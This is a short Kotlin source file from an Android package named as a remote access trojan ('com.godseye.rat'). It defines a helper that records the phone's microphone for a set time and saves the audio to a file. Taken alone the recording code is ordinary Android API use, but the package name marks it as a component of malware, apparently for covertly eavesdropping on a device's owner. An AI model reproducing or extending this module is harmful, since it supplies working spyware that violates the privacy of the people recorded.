package com.godseye.rat

import android.content.Context
import android.media.MediaRecorder
import android.os.Build
import java.io.File

object MicRecord {

    /**
     * Record audio for [durationMs] ms. Saves to [outFile] as AAC/MPEG4.
     * Blocking — call from a background thread.
     * Returns true on success.
     *
     * MediaRecorder requires a Context on API 31+ — it must be passed in.
     */
    fun record(ctx: Context, outFile: File, durationMs: Long = 15_000L): Boolean {
        val mr = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            MediaRecorder(ctx)
        } else {
            @Suppress("DEPRECATION")
            MediaRecorder()
        }
        return try {
            mr.apply {
                setAudioSource(MediaRecorder.AudioSource.MIC)
                setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                setAudioEncodingBitRate(128_000)
                setAudioSamplingRate(44_100)
                setOutputFile(outFile.absolutePath)
                prepare()
                start()
            }
            Thread.sleep(durationMs)
            mr.stop()
            true
        } catch (_: Throwable) {
            false
        } finally {
            try { mr.release() } catch (_: Throwable) { }
        }
    }
}
